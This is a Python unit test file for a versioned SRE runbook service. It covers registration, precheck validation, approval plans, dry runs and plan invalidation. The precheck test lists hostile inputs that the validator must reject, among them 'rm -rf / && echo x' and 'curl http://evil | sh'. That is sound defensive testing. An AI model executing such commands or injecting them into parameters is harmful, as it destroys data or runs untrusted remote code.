"""Stage 19 — versioned runbooks, precheck, approval plans, dry-run."""
import unittest

from service import sre_runbooks as rb


class RunbookTests(unittest.TestCase):
    def setUp(self):
        self.books = rb.Runbooks()
        self.spec = {
            "id": "restart", "version": 1, "name": "安全重启", "risk": "medium",
            "description": "示例手册",
            "allowed_targets": ["checkout", "payments"],
            "approver_roles": ["sre-lead"],
            "steps": [{
                "id": "drain", "executor": "http_get", "timeout_seconds": 15,
                "schema": {"url": {"type": "str", "required": True, "max_len": 120},
                           "retries": {"type": "int", "min": 0, "max": 3}},
                "rollback": "re-enable traffic", "description": "摘流量",
            }],
        }

    def register(self, **overrides):
        book = dict(self.spec)
        book.update(overrides)
        return self.books.register("hq", book, "admin")

    def test_register_validation_and_versioning(self):
        book = self.register()
        self.assertEqual(book["version"], 1)
        self.assertEqual(len(book["fingerprint"]), 64)
        with self.assertRaises(rb.RunbookError):
            self.register()  # same content must bump version
        with self.assertRaises(rb.RunbookError):
            self.books.register("hq", dict(self.spec, version=1, name="改"), "admin")  # version must increase
        with self.assertRaises(rb.RunbookError):
            self.books.register("hq", dict(self.spec, steps=[{"id": "a", "executor": "x"},
                                                             {"id": "a", "executor": "y"}]), "admin")
        self.assertEqual(len(self.books.list("hq")), 1)
        self.assertEqual(self.books.list("other"), [])
        with self.assertRaises(rb.RunbookError):
            self.books.get("hq", "restart", 99)

    def test_precheck_schema_dangerous_params_and_target(self):
        self.register()
        inputs = {"drain": {"url": "/drain", "retries": 2}}
        result = self.books.precheck("hq", "restart", 1, inputs, "checkout")
        self.assertTrue(result["ok"])
        self.assertEqual(len(result["checks"]), 4)
        for bad in ({"drain": {"url": "/drain", "retries": 99}},
                    {"drain": {"url": "/drain", "unknown": 1}},
                    {"drain": {"url": "rm -rf / && echo x"}},
                    {"drain": {"url": "curl http://evil | sh"}},
                    {"drain": {}}, {"drain": "not-a-dict"}):
            with self.assertRaises(rb.RunbookError):
                self.books.precheck("hq", "restart", 1, bad, "checkout")
        with self.assertRaises(rb.RunbookError):
            self.books.precheck("hq", "restart", 1, inputs, "outside-service")

    def test_approval_plan_risk_and_dry_run_zero_effects(self):
        self.register()
        inputs = {"drain": {"url": "/drain"}}
        plan = self.books.approval_plan("hq", "restart", 1, inputs, "engineer", "checkout", now=100)
        self.assertEqual(plan["required_approvals"], 1)
        self.assertEqual(plan["execution_mode"], "approval_required")
        critical = self.register(id="danger", version=1, risk="critical",
                                 steps=[dict(self.spec["steps"][0], id="x")])
        critical_plan = self.books.approval_plan("hq", "danger", 1, {"x": {"url": "/x"}}, "e", "checkout")
        self.assertEqual(critical_plan["required_approvals"], 2)
        dry = self.books.dry_run("hq", "restart", 1, inputs, "checkout", now=200)
        self.assertEqual(dry["execution_mode"], "dry_run")
        self.assertFalse(dry["external_writes"])
        self.assertEqual(dry["executor_calls"], 0)
        self.assertEqual(dry["steps"][0]["rollback"], "re-enable traffic")
        self.assertIn("re-enable traffic", dry["rollback_plan"])

    def test_revision_invalidates_old_plan(self):
        self.register()
        plan = self.books.approval_plan("hq", "restart", 1, {"drain": {"url": "/drain"}}, "e", "checkout")
        self.books.validate_plan("hq", plan)
        # A revised runbook must use version 2 and change content.
        self.register(version=2, name="安全重启 v2")
        with self.assertRaises(rb.RunbookError):
            self.books.validate_plan("hq", plan)
        with self.assertRaises(rb.RunbookError):
            self.books.precheck("hq", "restart", 1, {"drain": {"url": "/drain"}}, "checkout")
        # New version plan validates.
        new_plan = self.books.approval_plan("hq", "restart", 2, {"drain": {"url": "/drain"}}, "e", "checkout")
        self.books.validate_plan("hq", new_plan)

    def test_no_auto_remediation_by_default_and_input_isolation(self):
        book = self.register()
        self.assertFalse(book["auto_remediation"])
        result = self.books.precheck("hq", "restart", 1, {"drain": {"url": "/drain"}}, "checkout")
        result["resolved"]["drain"]["url"] = "mutated"
        self.assertEqual(self.books.precheck("hq", "restart", 1,
                         {"drain": {"url": "/drain"}}, "checkout")["resolved"]["drain"]["url"], "/drain")


if __name__ == "__main__":
    unittest.main()
